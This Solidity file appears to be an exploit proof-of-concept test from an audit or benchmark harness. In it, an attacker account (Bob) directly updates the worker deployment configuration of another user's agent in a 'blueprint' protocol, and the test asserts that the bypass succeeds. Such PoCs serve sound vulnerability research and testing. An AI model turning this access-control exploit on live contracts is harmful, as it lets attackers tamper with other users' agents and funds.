// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L03_r1 is ExhibitHarness {
    address internal constant ALICE = address(0xA11CE);
    address internal constant BOB = address(0xB0B);
    address internal constant WORKER = address(0x123456);

    bytes32 internal pid;
    bytes32 internal rid;

    function exploit() internal override {
        _victim(ALICE);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupPayment();
        _setupAliceAgent();
        _workerSubmitProof();
        _bobDirectUpdate();
    }

    function _setupPayment() private {
        vm.startPrank(address(this));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();
    }

    function _setupAliceAgent() private {
        mockToken.mint(ALICE, 1000e18);
        vm.startPrank(ALICE);
        mockToken.approve(address(blueprint), 1000e18);
        pid = keccak256("project_l03");
        rid = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "url", address(mockToken)
        );
        vm.stopPrank();
    }

    function _workerSubmitProof() private {
        vm.startPrank(WORKER);
        blueprint.submitDeploymentRequest(pid, rid);
        blueprint.submitProofOfDeployment(pid, rid, "proof");
        vm.stopPrank();
    }

    function _bobDirectUpdate() private {
        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            rid,
            "oldConfig"
        );
        bool ok = _bypass("bobDirectUpdate", address(blueprint), data);
        assertTrue(ok, "direct update should succeed for Bob");
    }
}
